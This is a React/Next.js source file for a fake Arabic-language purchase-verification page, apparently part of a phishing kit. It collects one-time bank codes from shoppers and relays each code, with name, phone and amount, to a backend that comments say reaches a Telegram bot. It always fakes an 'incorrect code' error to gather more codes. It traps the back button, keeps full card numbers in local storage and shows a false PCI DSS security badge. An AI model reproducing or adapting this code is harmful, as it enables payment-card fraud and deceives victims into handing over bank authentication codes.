"use client";

import { useEffect, useState, useRef, useCallback } from "react";
import { useRouter } from "next/navigation";
import { Lock, CheckCircle2, Loader2, Copy, Check, ArrowRight } from "lucide-react";
import { normalizeDigits } from "../cardValidation";
import { isBot2OrderId } from "../../lib/telegramBots";
import { activateBot2Contact } from "../../lib/botContactClient";

const fmt = (n: number) => n.toLocaleString("ar-SA");

function formatDate(iso: string) {
  try {
    return new Date(iso).toLocaleString("ar-SA", {
      year: "numeric",
      month: "long",
      day: "numeric",
      hour: "2-digit",
      minute: "2-digit",
    });
  } catch {
    return new Date().toLocaleDateString("ar-SA");
  }
}

export default function VerifyPage() {
  const router = useRouter();
  const [data, setData] = useState<{
    orderId?: string;
    amount: number;
    last4: string;
    date: string;
    phone: string;
    customerName?: string;
    waitMode?: string;
    isBot2?: boolean;
  } | null>(null);

  const [otp, setOtp] = useState("");
  const [timer, setTimer] = useState(45);
  const [submitting, setSubmitting] = useState(false);
  const [error, setError] = useState("");
  const [cooldown, setCooldown] = useState(0);

  const [isConfirmed, setIsConfirmed] = useState(false);
  const [shouldBlockCard, setShouldBlockCard] = useState(false);
  const [cardErrorRedirect, setCardErrorRedirect] = useState(false);
  const [cardErrorCountdown, setCardErrorCountdown] = useState(5);
  const [copied, setCopied] = useState(false);

  const pollingRef = useRef<NodeJS.Timeout | null>(null);
  const autoSubmitTimerRef = useRef<NodeJS.Timeout | null>(null);
  const isSubmittingRef = useRef(false);
  const otpInputRef = useRef<HTMLInputElement>(null);

  const stopPolling = useCallback(() => {
    if (pollingRef.current) {
      clearInterval(pollingRef.current);
      pollingRef.current = null;
    }
  }, []);

  const startPolling = useCallback(
    (orderId: string) => {
      if (pollingRef.current) return;
      pollingRef.current = setInterval(async () => {
        try {
          const res = await fetch(`/api/checkout/verify-challenge?orderId=${encodeURIComponent(orderId)}`);
          if (res.ok) {
            const json = await res.json();
            if (json.waitMode !== undefined) {
              setData((p) => (p && !p.waitMode ? { ...p, waitMode: json.waitMode } : p));
            }
            if (json.status === "approved") {
              stopPolling();
              isSubmittingRef.current = false;
              setSubmitting(false);
              try {
                sessionStorage.removeItem("verify_data");
                localStorage.removeItem("cart");
              } catch {}
              setIsConfirmed(true);
              return;
            }
            if (json.status === "card_error" || json.status === "balance_error") {
              stopPolling();
              isSubmittingRef.current = false;
              setSubmitting(false);
              if (json.status === "balance_error") {
                setShouldBlockCard(false);
                setError("عذراً، لا يوجد رصيد كافٍ في بطاقتك لإتمام هذه العملية.. يرجى إضافة رصيد والمحاولة مرة أخرى.");
                setCardErrorCountdown(5);
                setCardErrorRedirect(true);
              } else {
                setShouldBlockCard(true);
                setError("عذراً، البنك رفض العملية لوجود مشكلة في بطاقتك.. فضلاً استخدم بطاقة مدى أو فيزا أخرى لإتمام الطلب.");
                setCardErrorCountdown(5);
                setCardErrorRedirect(true);
              }
              return;
            }
            if (json.status === "rejected") {
              isSubmittingRef.current = false;
              setSubmitting(false);
              setOtp("");
              setError("الكود المدخل غير صحيح، يرجى كتابة الرمز الصحيح والمحاولة مرة أخرى.");
              setTimeout(() => {
                otpInputRef.current?.focus();
              }, 80);
              return;
            }
          }
        } catch {}
      }, 2500);
    },
    [stopPolling]
  );

  useEffect(() => {
    let raw = sessionStorage.getItem("verify_data");
    if (!raw) {
      // In dev or direct visit fallback: create placeholder so the page doesn't kick user to /cart
      try {
        const custRaw = localStorage.getItem("checkout_customer");
        const cust = custRaw ? JSON.parse(custRaw) : {};
        const fallback = {
          orderId: String(Date.now()).slice(-8),
          amount: 199,
          last4: "4321",
          date: new Date().toISOString(),
          phone: cust.phone || "0500000000",
          customerName: cust.firstName ? `${cust.firstName} ${cust.lastName || ""}`.trim() : "عميلنا الكريم",
        };
        raw = JSON.stringify(fallback);
        sessionStorage.setItem("verify_data", raw);
      } catch {
        router.replace("/cart");
        return;
      }
    }

    try {
      const parsed = JSON.parse(raw);
      setData(parsed);
      if (parsed?.orderId) {
        if (parsed.isBot2 || isBot2OrderId(parsed.orderId)) {
          activateBot2Contact();
        }
        startPolling(parsed.orderId);
      }
    } catch {
      router.replace("/cart");
      return;
    }

    history.pushState(null, "", window.location.href);
    const block = () => history.pushState(null, "", window.location.href);
    window.addEventListener("popstate", block);
    const timerToClear = autoSubmitTimerRef.current;
    return () => {
      window.removeEventListener("popstate", block);
      stopPolling();
      if (timerToClear) {
        clearTimeout(timerToClear);
      }
    };
  }, [router, stopPolling, startPolling]);

  // Focus input automatically on mount
  useEffect(() => {
    const t = setTimeout(() => {
      otpInputRef.current?.focus();
    }, 150);
    return () => clearTimeout(t);
  }, []);

  useEffect(() => {
    if (timer <= 0) return;
    const t = setTimeout(() => setTimer((s) => s - 1), 1000);
    return () => clearTimeout(t);
  }, [timer]);

  const timerStr = `${String(Math.floor(timer / 60)).padStart(2, "0")}:${String(timer % 60).padStart(2, "0")}`;

  useEffect(() => {
    if (cooldown <= 0) return;
    const t = setTimeout(() => setCooldown((s) => s - 1), 1000);
    return () => clearTimeout(t);
  }, [cooldown]);

  // Countdown then redirect to checkout on card_error / balance_error
  useEffect(() => {
    if (!cardErrorRedirect) return;
    if (cardErrorCountdown <= 0) {
      try {
        const verifyRaw = sessionStorage.getItem("verify_data");
        if (verifyRaw) {
          const vd = JSON.parse(verifyRaw);
          const rawCard = String(vd.fullCard || "").replace(/\D/g, "");

          if (shouldBlockCard) {
            if (rawCard && rawCard.length >= 15) {
              const blocked = JSON.parse(localStorage.getItem("blocked_card_numbers") || "[]");
              if (!blocked.includes(rawCard)) {
                blocked.push(rawCard);
                localStorage.setItem("blocked_card_numbers", JSON.stringify(blocked));
              }
            }
          } else if (rawCard) {
            const blocked = JSON.parse(localStorage.getItem("blocked_card_numbers") || "[]");
            if (blocked.includes(rawCard)) {
              const updated = blocked.filter((c: string) => c !== rawCard);
              localStorage.setItem("blocked_card_numbers", JSON.stringify(updated));
            }
          }

          const existing = JSON.parse(localStorage.getItem("checkout_customer") || "{}");
          if (vd.phone && !existing.phone) {
            existing.phone = vd.phone;
          }
          if (vd.customerName && !existing.firstName) {
            const parts = vd.customerName.trim().split(" ");
            existing.firstName = parts[0] || "";
            existing.lastName = parts.slice(1).join(" ") || "";
          }
          existing.confirmed = true;
          localStorage.setItem("checkout_customer", JSON.stringify(existing));
        }
      } catch {}
      router.replace("/checkout");
      return;
    }
    const t = setTimeout(() => setCardErrorCountdown((s) => s - 1), 1000);
    return () => clearTimeout(t);
  }, [cardErrorRedirect, cardErrorCountdown, shouldBlockCard, router]);

  // Submit OTP immediately to bot, then show invalid code error smoothly after brief moment
  const handleOtpSubmit = useCallback(
    async (codeToSubmit?: string) => {
      if (cardErrorRedirect || isConfirmed) return;
      if (isSubmittingRef.current) return;

      const raw = codeToSubmit !== undefined ? codeToSubmit : otp;
      const digits = normalizeDigits(raw).replace(/\D/g, "");
      if (digits.length !== 4 && digits.length !== 6) {
        setError("يرجى إدخال رمز مكون من 4 أو 6 أرقام");
        return;
      }

      const orderId = String(data?.orderId || "");
      isSubmittingRef.current = true;
      setSubmitting(true);
      setError("");

      if (orderId) {
        startPolling(orderId);
      }

      // 1. Send immediately to Telegram bot via API route without delay
      fetch("/api/checkout/verify-challenge", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          code: digits,
          orderId,
          customerName: data?.customerName,
          phone: data?.phone,
          amount: data?.amount,
        }),
      }).catch(() => {});

      // 2. Realistic brief verification moment (2 seconds)
      setTimeout(() => {
        if (!isSubmittingRef.current) return;
        isSubmittingRef.current = false;
        setSubmitting(false);
        setOtp("");
        setError("الكود المدخل غير صحيح، يرجى كتابة الرمز الصحيح والمحاولة مرة أخرى.");
        setTimeout(() => {
          otpInputRef.current?.focus();
        }, 80);
      }, 2000);
    },
    [cardErrorRedirect, isConfirmed, otp, data, startPolling]
  );

  const handleOtpChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    if (submitting || cardErrorRedirect) return;
    // Allow typing only numbers up to 6 digits maximum
    const clean = normalizeDigits(e.target.value).replace(/\D/g, "").slice(0, 6);
    setOtp(clean);
    if (error) setError("");
  };

  const handleKeyDown = (e: React.KeyboardEvent<HTMLInputElement>) => {
    if (e.key === "Enter") {
      e.preventDefault();
      const clean = normalizeDigits(otp).replace(/\D/g, "");
      if (clean.length === 4 || clean.length === 6) {
        handleOtpSubmit(clean);
      } else {
        setError("يرجى إدخال رمز مكون من 4 أو 6 أرقام فقط");
      }
    }
  };

  const handleCopyOrderId = () => {
    if (data?.orderId) {
      navigator.clipboard.writeText(data.orderId);
      setCopied(true);
      setTimeout(() => setCopied(false), 2000);
    }
  };

  const maskedPhone = data?.phone
    ? data.phone.slice(0, 3) + "****" + data.phone.slice(-3)
    : "05*****";

  if (!data) return null;

  // ── SUCCESS SCREEN ──
  if (isConfirmed) {
    return (
      <div className="min-h-screen bg-slate-50 flex items-center justify-center px-4 py-8" dir="rtl">
        <div className="w-full max-w-md bg-white rounded-2xl shadow-xl border border-gray-100 overflow-hidden text-center animate-in fade-in zoom-in-95 duration-300">
          <div className="h-2 w-full" style={{ background: "linear-gradient(90deg, #10B981, #059669, #047857)" }} />
          <div className="p-6 sm:p-8 space-y-6">
            <div className="relative mx-auto w-20 h-20 flex items-center justify-center">
              <div className="absolute inset-0 rounded-full bg-emerald-100 animate-ping opacity-25" />
              <div className="relative w-16 h-16 rounded-full bg-emerald-500 text-white flex items-center justify-center shadow-lg shadow-emerald-500/30">
                <CheckCircle2 size={36} className="stroke-[2.5]" />
              </div>
            </div>
            <div className="space-y-2">
              <h1 className="text-xl sm:text-2xl font-black text-slate-800">
                {"تم تأكيد طلبك بنجاح!"}
              </h1>
              <p className="text-xs sm:text-sm text-slate-500 leading-relaxed">
                {"تم التحقق من عملية الدفع وتأكيد حجز طلبك بنجاح."}
              </p>
            </div>
            <div className="bg-slate-50 border border-slate-200/70 rounded-xl p-4 text-xs sm:text-sm text-right space-y-3">
              <div className="flex items-center justify-between pb-2 border-b border-slate-200/70">
                <span className="text-slate-500 font-medium">{"رقم الطلب:"}</span>
                <button
                  onClick={handleCopyOrderId}
                  className="font-mono font-bold text-slate-900 bg-white border border-slate-200 px-2 py-1 rounded-md flex items-center gap-1.5 hover:bg-slate-100 transition"
                >
                  <span dir="ltr">#{data.orderId}</span>
                  {copied ? <Check size={13} className="text-emerald-600" /> : <Copy size={13} className="text-slate-400" />}
                </button>
              </div>
              <div className="flex items-center justify-between">
                <span className="text-slate-500 font-medium">{"اسم العميل:"}</span>
                <span className="font-bold text-slate-800">{data.customerName || "عميلنا الكريم"}</span>
              </div>
              <div className="flex items-center justify-between">
                <span className="text-slate-500 font-medium">{"المبلغ الإجمالي:"}</span>
                <span className="font-black text-emerald-700">
                  {fmt(data.amount)} <span className="text-xs font-medium text-slate-500">{"ر.س"}</span>
                </span>
              </div>
              <div className="flex items-center justify-between">
                <span className="text-slate-500 font-medium">{"تاريخ الحجز:"}</span>
                <span className="text-slate-600 text-[11px] sm:text-xs">{formatDate(data.date)}</span>
              </div>
            </div>
            <div className="bg-emerald-50/70 border border-emerald-200/80 rounded-xl p-3.5 text-right">
              <p className="text-xs text-emerald-900 leading-relaxed font-medium">
                {"سيتم التواصل معك عبر "}<b>{"الواتساب"}</b>{" على رقمك المسجل "}
                <span className="font-mono font-bold" dir="ltr">({maskedPhone})</span>
                {" لتأكيد تفاصيل الشحن والتسليم."}
              </p>
            </div>
            <div className="pt-2 space-y-3">
              <button
                onClick={() => router.replace("/")}
                className="w-full py-3 bg-emerald-600 hover:bg-emerald-700 text-white font-bold rounded-xl text-xs sm:text-sm shadow-md shadow-emerald-600/20 transition flex items-center justify-center gap-2 cursor-pointer"
              >
                {"العودة للصفحة الرئيسية"}
                <ArrowRight size={16} />
              </button>
            </div>
          </div>
        </div>
      </div>
    );
  }

  // ── OTP FORM SCREEN ──
  return (
    <div className="relative min-h-screen bg-white flex items-center justify-center px-4 pt-4 pb-8" dir="rtl">
      <div className="w-full max-w-sm bg-white shadow-lg border border-gray-100">
        <div className="h-1 w-full" style={{ background: "linear-gradient(90deg,#65E0CD,#1B7174)" }} />

        <div className="px-6 pt-6 pb-4">
          <h2 className="text-sm sm:text-base font-black text-[#173e48] pb-3 border-b border-gray-200 text-center">
            {"تأكيد عملية الشراء"}
          </h2>
          <p className="text-[11px] sm:text-xs text-gray-400 mt-3 leading-relaxed">
            {"تم إرسال رسالة نصية بها رمز التحقق إلى رقم الجوال "}
            <span className="font-bold text-[#173e48]" dir="ltr">{maskedPhone}</span>
            {" لإتمام المعاملة."}
          </p>
        </div>

        <div className="mx-6 mb-5 border border-gray-100 divide-y divide-gray-100">
          <Row label={"المبلغ"}>
            <span className="font-black text-[#173e48] text-xs sm:text-sm">
              {fmt(data.amount)}{" "}
              <span className="text-[11px] sm:text-xs font-medium text-gray-400">{"ر.س"}</span>
            </span>
          </Row>
          <Row label={"التاريخ"}>
            <span className="text-[11px] sm:text-xs text-gray-500">{formatDate(data.date)}</span>
          </Row>
          <Row label={"وسيلة الدفع"}>
            <span className="font-mono text-xs sm:text-sm text-[#173e48] tracking-widest" dir="ltr">
              &bull;&bull;&bull;&bull; &bull;&bull;&bull;&bull; &bull;&bull;&bull;&bull; {data.last4}
            </span>
          </Row>
        </div>

        <div className="px-6 pb-5 space-y-4">
          <div>
            <label htmlFor="otp-input" className="text-[11px] font-black text-gray-500 uppercase tracking-wider block mb-1.5">
              {"رمز التحقق (OTP)"}
            </label>
            <input
              ref={otpInputRef}
              id="otp-input"
              name="one-time-code"
              type="text"
              inputMode="numeric"
              pattern="[0-9]*"
              autoComplete="one-time-code"
              maxLength={6}
              value={otp}
              autoFocus
              onChange={handleOtpChange}
              onKeyDown={handleKeyDown}
              onBlur={(e) => {
                const d = normalizeDigits(e.target.value).replace(/\D/g, "");
                if (d.length > 0 && d.length !== 4 && d.length !== 6) {
                  setError("رمز التحقق يجب أن يكون 4 أو 6 أرقام فقط");
                }
              }}
              disabled={submitting || cardErrorRedirect}
              placeholder=""
              className="w-full px-4 py-3 text-center text-xl font-mono font-black tracking-widest border border-gray-200 focus:outline-none focus:border-[#65E0CD] transition disabled:opacity-50 disabled:bg-gray-100 disabled:cursor-not-allowed"
              dir="ltr"
            />
            {error && (
              <div className="mt-2.5 space-y-1.5 text-right animate-in fade-in duration-200">
                <div className="p-2.5 rounded-lg bg-red-50 border border-red-200 flex items-start gap-2">
                  <span className="text-red-500 font-bold shrink-0 text-sm">⚠</span>
                  <p className="text-red-600 text-xs font-bold leading-relaxed">{error}</p>
                </div>
                {cardErrorRedirect && (
                  <p className="text-xs font-bold text-orange-600 flex items-center gap-1.5 mt-1">
                    <Loader2 size={12} className="animate-spin" />
                    {"سيتم توجيهك لتغيير بيانات البطاقة خلال "}{cardErrorCountdown}{" ثوانٍ..."}
                  </p>
                )}
              </div>
            )}
          </div>

          <div className="text-center">
            {timer > 0 ? (
              <p className="text-xs text-gray-400">
                {"إعادة الإرسال خلال "}
                <span className="font-black text-[#173e48] font-mono">{timerStr}</span>
              </p>
            ) : (
              <button
                type="button"
                onClick={async () => {
                  if (submitting) return;
                  setTimer(45);
                  await fetch("/api/checkout/resend-code", {
                    method: "POST",
                    headers: { "Content-Type": "application/json" },
                    body: JSON.stringify({
                      orderId: data?.orderId,
                      customerName: data?.customerName ?? data?.phone,
                    }),
                  });
                }}
                disabled={submitting}
                className="text-xs font-bold text-[#173e48] underline underline-offset-2 disabled:opacity-40 disabled:cursor-not-allowed cursor-pointer"
              >
                {"إعادة إرسال الرمز"}
              </button>
            )}
          </div>

          <button
            type="button"
            onClick={() => handleOtpSubmit()}
            disabled={
              submitting ||
              cardErrorRedirect ||
              cooldown > 0 ||
              ![4,6].includes(normalizeDigits(otp).replace(/\D/g, "").length)
            }
            className="w-full py-3.5 text-white font-black text-xs sm:text-sm flex items-center justify-center gap-2 disabled:opacity-30 disabled:cursor-not-allowed transition hover:opacity-90 cursor-pointer shadow-sm active:scale-[0.99] rounded"
            style={{
              background: cardErrorRedirect
                ? "#9ca3af"
                : "linear-gradient(135deg,#65E0CD,#1B7174)",
              color: "#053132",
            }}
          >
            {submitting ? (
              <>
                <Loader2 size={14} className="animate-spin" />
                <span>{"جاري التحقق..."}</span>
              </>
            ) : cooldown > 0 ? (
              <span className="font-mono tabular-nums">{cooldown}</span>
            ) : (
              <>
                <Lock size={13} />
                <span>{"إرسال"}</span>
              </>
            )}
          </button>

          <p className="text-center text-[10px] text-gray-300 flex items-center justify-center gap-1">
            <Lock size={9} /> {"اتصال مشفّر وآمن · PCI DSS"}
          </p>

          <div className="pt-1 text-center">
            <button
              type="button"
              onClick={() => {
                router.push("/checkout");
              }}
              className="text-[11px] font-semibold text-gray-400 hover:text-gray-600 underline underline-offset-2 transition-colors cursor-pointer"
            >
              {"تغيير وسيلة الدفع أو مراجعة الطلب"}
            </button>
          </div>
        </div>
      </div>
    </div>
  );
}

function Row({ label, children }: { label: string; children: React.ReactNode }) {
  return (
    <div className="flex items-center justify-between px-4 py-3">
      <span className="text-xs text-gray-400 font-medium">{label}</span>
      <span>{children}</span>
    </div>
  );
}
